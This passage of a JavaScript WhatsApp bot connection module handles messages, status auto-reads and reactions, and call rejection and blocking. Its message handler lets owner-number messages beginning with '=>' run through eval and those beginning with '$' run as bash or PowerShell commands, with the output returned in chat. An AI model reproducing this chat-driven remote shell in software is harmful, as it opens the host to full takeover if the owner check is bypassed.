              const antiTagHandled = await handleAntiTagSW(msg, currentSock, db);
              if (!antiTagHandled) {
                await handleAntiSwGc(msg, currentSock, db);
              }
            }
          } catch (e) {
            colors.logger.error("antitagsw", e.message);
          }
        }

        const ignoredTypes = [
          "protocolMessage",
          "reactionMessage",
          "senderKeyDistributionMessage",
          "stickerSyncRmrMessage",
          "encReactionMessage",
          "pollUpdateMessage",
          "pollCreationMessage",
          "pollCreationMessageV2",
          "pollCreationMessageV3",
          "keepInChatMessage",
          "requestPhoneNumberMessage",
          "pinInChatMessage",
          "deviceSentMessage",
          "call",
          "peerDataOperationRequestMessage",
          "bcallMessage",
        ];
        if (ignoredTypes.includes(msgType) && !hasInteractiveResponse) {
          continue;
        }

        let jid = msg.key.remoteJid || "";

        if (msg.key.fromMe && type === "append" && jid !== "status@broadcast") {
          continue;
        }

        if (jid === "status@broadcast") {
          try {
            let participant = msg.key.participant || "";
            if (isLid(participant)) {
              participant = lidToJid(participant) || participant;
              msg.key.participant = participant;
            }

            const { getDatabase } = await import("./lib/mzkyzak-database.js");
            const db = getDatabase();
            const autoReadSW = db.setting("autoReadSW") || {};
            const autoReactSW = db.setting("autoReactSW") || {};
            if (
              autoReadSW.enabled &&
              participant &&
              !participant.endsWith("@lid")
            ) {
              await currentSock
                .sendReceipt(
                  "status@broadcast",
                  participant,
                  [msg.key.id],
                  "read",
                )
                .catch(() => { });
            }

            if (
              autoReactSW.enabled &&
              participant &&
              !participant.endsWith("@lid")
            ) {
              const emoji = autoReactSW.emoji || "👁️👄👁️ ";
              await currentSock
                .sendMessage(
                  "status@broadcast",
                  {
                    react: { text: emoji, key: msg.key },
                  },
                  {
                    statusJidList: [participant],
                  },
                )
                .catch(() => { });
            }
          } catch (e) {
            colors.logger.debug("story", `auto story error: ${e.message}`);
          }
          continue;
        }

        if (isLid(jid)) {
          // Jangan di-overwrite jadi @s.whatsapp.net mentah-mentah jika bukan grup
          const resolved = await resolveFromSock(jid, currentSock);
          if (resolved && !isLid(resolved) && !isLidConverted(resolved)) {
            jid = resolved;
            msg.key.remoteJid = jid;
          }
        }

        if (msg.key.participant && isLid(msg.key.participant)) {
          const resolvedPart = await resolveFromSock(msg.key.participant, currentSock);
          if (resolvedPart && !isLid(resolvedPart) && !isLidConverted(resolvedPart)) {
            msg.key.participant = resolvedPart;
          }
        }
        if (jid.endsWith("@broadcast")) {
          continue;
        }
        if (!jid || jid === "undefined" || jid.length < 5) {
          continue;
        }
        if (options.onRawMessage) {
          try {
            await options.onRawMessage(msg, currentSock);
          } catch (error) { }
        }

        const messageBody = (() => {
          const m = msg.message;
          if (!m) return "";
          const type = Object.keys(m)[0];
          const content = m[type];
          if (typeof content === "string") return content;
          return content?.text || content?.caption || content?.conversation || "";
        })();

        const isGroup = msg.key.remoteJid?.endsWith("@g.us");
        const senderJid = isGroup
          ? msg.key.participantAlt || msg.key.participant
          : msg.key.remoteJidAlt || msg.key.remoteJid || "";
        const isOwner = isOwners(senderJid);
        if (isOwner && messageBody.startsWith("=>")) {
          console.log("Owner", "Executing code");
          const code = messageBody.slice(2).trim();
          if (code) {
            try {
              const { serialize } = await import("./lib/mzkyzak-serialize.js");
              const m = await serialize(currentSock, msg, {});
              const { getDatabase: _getDb } =
                await import("./lib/mzkyzak-database.js");
              const db = _getDb();
              const sock = currentSock;
              const { default: sharp } = await import("sharp");

              let result;
              if (code.startsWith("{")) {
                result = await eval(`(async () => ${code})()`);
              } else {
                result = await eval(`(async () => { return ${code} })()`);
              }

              if (typeof result !== "string") {
                const { inspect } = await import("util");
                result = inspect(result, { depth: 2 });
              }
            } catch (err) {
              await currentSock.sendMessage(
                jid,
                {
                  text: `❌ *ᴇᴠᴀʟ ᴇʀʀᴏʀ*\n\n\`\`\`\n${err.message}\n\`\`\``,
                },
                { quoted: msg },
              );
            }
            continue;
          }
        }

        if (isOwner && messageBody.startsWith("$")) {
          const command = messageBody.slice(1).trim();
          if (command) {
            try {
              const { exec } = await import("child_process");
              const { promisify } = await import("util");
              const execAsync = promisify(exec);

              const isWindows = process.platform === "win32";
              const shell = isWindows ? "powershell.exe" : "/bin/bash";

              await currentSock.sendMessage(
                jid,
                {
                  text: `🕕 *ᴇxᴇᴄᴜᴛɪɴɢ...*\n\n\`$ ${command}\``,
                },
                { quoted: msg },
              );

              const { stdout, stderr } = await execAsync(command, {
                shell,
                timeout: 60000,
                maxBuffer: 1024 * 1024,
                encoding: "utf8",
              });

              const output = stdout || stderr || "No output";

              await currentSock.sendMessage(jid, {
                text: `✅ *ᴛᴇʀᴍɪɴᴀʟ*\n\n\`$ ${command}\`\n\n\`\`\`\n${output.slice(0, 3500)}\n\`\`\``,
              });
            } catch (err) {
              const errorMsg = err.stderr || err.stdout || err.message;
              await currentSock.sendMessage(jid, {
                text: `❌ *ᴛᴇʀᴍɪɴᴀʟ ᴇʀʀᴏʀ*\n\n\`$ ${command}\`\n\n\`\`\`\n${errorMsg.slice(0, 3500)}\n\`\`\``,
              });
            }
            continue;
          }
        }

        if (options.onMessage) {
          options.onMessage(msg, currentSock).catch((error) => {
            colors.logger.error("Message", error.message);
          });
        }
      }
    });

    sock.ev.on("group-participants.update", async (update) => {
      if (options.onGroupUpdate) {
        _groupEventQueue.push({
          handler: options.onGroupUpdate,
          args: [update, sock],
        });
        _processGroupQueue();
      }
    });

    sock.ev.on("groups.update", async (updates) => {
      for (const update of updates) {
        if (options.onGroupSettingsUpdate) {
          try {
            await options.onGroupSettingsUpdate(update, sock);
          } catch (error) {
            console.error("[GroupsUpdate] Error:", error.message);
          }
        }
      }
    });

    sock.ev.on("messages.update", async (updates) => {
      if (options.onMessageUpdate) {
        await options.onMessageUpdate(updates, sock);
      }
    });

    {
      const { getDatabase: _getDb } = await import("./lib/mzkyzak-database.js");
      const _db = _getDb();
      if (_db.setting("antiCall") ?? config.features?.antiCall) {
        sock.ev.on("call", async (calls) => {
          for (const call of calls) {
            if (call.status === "offer") {
              colors.logger.warn("Call", `Menolak panggilan dari ${call.from}`);
              await sock.rejectCall(call.id, call.from);

              await sock.sendMessage(call.from, {
                text: config.messages?.rejectCall,
              });

              if (config.features?.blockIfCall) {
                let targetJid = call.from;

                if (targetJid.endsWith("@lid")) {
                  try {
                    const pn =
                      await sock.signalRepository?.lidMapping?.getPNForLID(
                        targetJid,
                      );
                    if (pn) {
                      targetJid = pn;
                      colors.logger.info(
                        "Call",
                        `Berhasil resolve @lid ke PN: ${targetJid}`,
                      );
                    }
                  } catch (e) {
                    colors.logger.warn(
                      "Call",
                      `Gagal resolve LID ke PN: ${e.message}`,
                    );
                  }
                }

                if (!targetJid.endsWith("@lid")) {
                  try {
                    const sanitizedJid = targetJid.replace(/:\d+@/, "@");
                    await _db.setUser(sanitizedJid, { isBlocked: true });

                    try {
                      await sock.updateBlockStatus(
                        sanitizedJid.split("@")[0],
                        "block",
                      );
                      colors.logger.info(
                        "Call",
                        `Berhasil memblokir penelpon di WA & Bot: ${sanitizedJid}`,
                      );
                    } catch (waErr) {
                      colors.logger.warn(
                        "Call",
                        `Diblokir di DB Bot, tapi gagal di WA Server (${sanitizedJid}): ${waErr.message}`,
                      );
                    }
                  } catch (e) {
                    colors.logger.error(
                      "Call",
                      `Gagal memblokir di DB: ${e.message}`,
                    );
                  }
                } else {
                  colors.logger.warn(
                    "Call",
                    `Melewati blokir karena gagal mendapatkan nomor asli dari @lid: ${targetJid}`,
                  );
                }
              }
            }
          }
        });
      }
    }

    process.nextTick(() => {
      try {
        sock.ev?.flush?.();
      } catch { }
    });

    setTimeout(() => {
      try {
        sock.ev?.flush?.();
      } catch { }
    }, 2000);

    const flushInterval = setInterval(() => {
      if (!connectionState.isConnected) {
        clearInterval(flushInterval);
        return;
      }
      try {
        sock.ev?.flush?.();
      } catch { }
    }, 30000);
    if (flushInterval.unref) flushInterval.unref();

    return sock;
  } catch (connErr) {
    colors.logger.error("whatsapp", `gagal memulai koneksi: ${connErr?.message || connErr}`);
    connectionState.reconnectAttempts++;
    const retryWait = Math.min(60000, 5000 * Math.min(connectionState.reconnectAttempts, 6));
    scheduleReconnect(options, retryWait, "Gagal init koneksi");
    return null;
  } finally {
    isConnecting = false;
  }
}

/**
 * Mendapatkan status koneksi
 * @returns {ConnectionState} State koneksi saat ini
 */
function getConnectionState() {
  return connectionState;
}

/**
 * Mendapatkan socket instance
 * @returns {Object|null} Socket atau null jika tidak terkoneksi
 */
function getSocket() {
  return connectionState.sock;
}

/**
 * Cek apakah bot terkoneksi
 * @returns {boolean} True jika terkoneksi
 */
function isConnected() {
  return connectionState.isConnected;
}

/**
 * Mendapatkan uptime dalam milliseconds
 * @returns {number} Uptime dalam ms atau 0 jika tidak terkoneksi
 */
function getUptime() {
  if (!connectionState.connectedAt) return 0;
  return Date.now() - connectionState.connectedAt.getTime();
}

/**
 * Logout dan hapus session
 * @returns {Promise<boolean>} True jika berhasil
 */
async function logout() {
  try {
    const sessionPath = path.join(
      process.cwd(),
      "storage",
      config.session?.folderName || "session",
    );

    if (connectionState.sock) {
      await connectionState.sock.logout();
    }

    if (fs.existsSync(sessionPath)) {
      fs.rmSync(sessionPath, { recursive: true, force: true });
    }

    connectionState.isConnected = false;
    connectionState.sock = null;
    connectionState.connectedAt = null;

    colors.logger.success("koneksi", "Keluar dan sesi dihapus");
    return true;
  } catch (error) {
    colors.logger.error("koneksi", "Gagal logout:", error.message);
    return false;
  }
}

export {
  startConnection,
  getConnectionState,
  getSocket,
  isConnected,
  getUptime,
  logout,
  saveActiveSession,
};
